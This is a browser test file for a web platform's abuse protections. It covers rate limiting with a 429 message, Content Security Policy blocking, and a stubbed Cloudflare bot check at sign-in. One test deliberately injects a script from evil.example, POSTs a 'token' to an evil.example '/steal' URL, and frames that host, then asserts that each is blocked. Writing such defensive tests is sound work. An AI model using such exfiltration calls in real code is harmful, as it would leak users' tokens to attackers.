// What a person sees of the protection against floods and programs (21_abuse_limits.sql, the headers in vercel.json and the
// optional Cloudflare check in js/auth.js). Cloudflare is replaced by a small stand-in; nothing leaves the computer.
import { after, before, test } from 'node:test';
import assert from 'node:assert/strict';
import { launch, open, ORIGIN, signedIn } from './helpers.mjs';
import { makeBackend, PASSWORD, PEOPLE } from './platform-backend.mjs';

let browser;
before(async () => { browser = await launch(); });
after(() => browser.close());
const fill = async (page) => { await page.evaluate(() => showAuthModal()); await page.fill('#ghj-li-email', PEOPLE.seeker.email); await page.fill('#ghj-li-pw', PASSWORD); };

test('someone over a limit gets a plain sentence with the time to wait, and the answer is 429', async () => {
  const b = await makeBackend();
  await b.rpc(PEOPLE.seeker.id, 'save_my_talent_profile', { p: { full_name: 'Ana Example' } });
  await b.sql(`insert into ghj_private.action_counts (who, action, used) values ('${PEOPLE.seeker.id}', 'talent.edit', 40)`);
  const { page, ctx, errors } = await open(browser, { backend: b.handle, now: new Date().toISOString() });
  await fill(page); await page.click('#ghj-li-btn'); await signedIn(page);
  const answer = page.waitForResponse((r) => r.url().includes('/rpc/save_my_talent_profile'));
  const said = await page.evaluate(() => GHJPlatform.call('save_my_talent_profile', { p: { full_name: 'Ana Changed' } }).catch((e) => [e.code, e.message]));
  assert.equal((await answer).status(), 429);
  assert.deepEqual(said, ['TOO_MANY', 'You have changed your talent profile many times in a short while. Please try again in about 24 hours.']);
  assert.equal((await b.sql('select full_name from public.talent_profiles'))[0].full_name, 'Ana Example');
  assert.deepEqual(errors, []);
  await ctx.close();
});

test('the page runs no code from, and sends nothing to, places it does not use', async () => {
  const { page, ctx, errors } = await open(browser, {});
  assert.deepEqual(errors, []);
  const r = await page.evaluate(async () => {
    const script = (src) => new Promise((ok) => { const s = document.createElement('script'); s.src = src; s.onload = () => ok('ran'); s.onerror = () => ok('refused'); document.head.appendChild(s); });
    const blocked = []; document.addEventListener('securitypolicyviolation', (e) => blocked.push(e.effectiveDirective));
    await script('https://evil.example/x.js'); await script('https://cdn.jsdelivr.net/npm/other-package/x.js');
    await fetch('https://evil.example/steal', { method: 'POST', body: 'token' }).catch(() => {});
    const f = document.createElement('iframe'); f.src = 'https://evil.example/'; document.body.appendChild(f);
    await new Promise((ok) => setTimeout(ok, 300));
    return blocked;
  });
  assert.deepEqual(r, ['script-src-elem', 'script-src-elem', 'connect-src', 'frame-src']);
  await ctx.close();
});

test('the check against programs: off without a key; with one, its answer goes along with signing in, and a failure is explained', async () => {
  const b = await makeBackend();
  const sent = [];
  const { page, ctx, errors } = await open(browser, { backend: (r, req, u, cors) => { if (u.searchParams.get('grant_type') === 'password' || u.pathname === '/auth/v1/recover') sent.push(req.postDataJSON()?.gotrue_meta_security?.captcha_token ?? null);
    return u.pathname === '/auth/v1/recover' ? r.fulfill({ status: 200, headers: cors, contentType: 'application/json', body: '{}' }) : b.handle(r, req, u, cors); }, now: new Date().toISOString() });
  let asked = 0;
  await page.route('https://challenges.cloudflare.com/**', (r) => { asked++; return r.fulfill({ contentType: 'application/javascript', body: `window.turnstile = { n: 0, render(box, o) { box.textContent = 'check'; setTimeout(() => window.__fail ? o['error-callback']() : o.callback('answer-' + ++this.n), 20); return 'w'; }, remove() {} };` }); });
  await fill(page); await page.click('#ghj-li-btn'); await signedIn(page);
  assert.deepEqual([sent, asked], [[null], 0]);
  await page.evaluate(() => authSignOut()); await page.waitForFunction(() => !currentUser);
  await page.evaluate(() => { GHJ_TURNSTILE_KEY = 'test-key'; });
  await page.evaluate(() => { window.__fail = true; });
  await fill(page); await page.click('#ghj-li-btn');
  await page.waitForFunction(() => /could not check that you are a person/.test(document.getElementById('ghj-login-banner').textContent));
  assert.equal(sent.length, 1, 'nothing was sent');
  assert.equal(await page.locator('.ghj-human').count(), 0);
  await page.evaluate(() => { window.__fail = false; });
  await page.click('#ghj-li-btn'); await signedIn(page);
  await page.evaluate(() => authSignOut()); await page.waitForFunction(() => !currentUser);
  await page.evaluate(() => { showAuthModal(); ghjShowPanel('forgot'); });
  await page.fill('#ghj-fp-email', PEOPLE.seeker.email); await page.click('#ghj-fp-btn');
  await page.waitForFunction(() => /password reset link/.test(document.getElementById('ghj-sent-msg').textContent));
  assert.deepEqual(sent, [null, 'answer-1', 'answer-2'], 'a new answer for every request');
  assert.equal(asked, 1);
  assert.deepEqual(errors, []);
  await ctx.close();
});
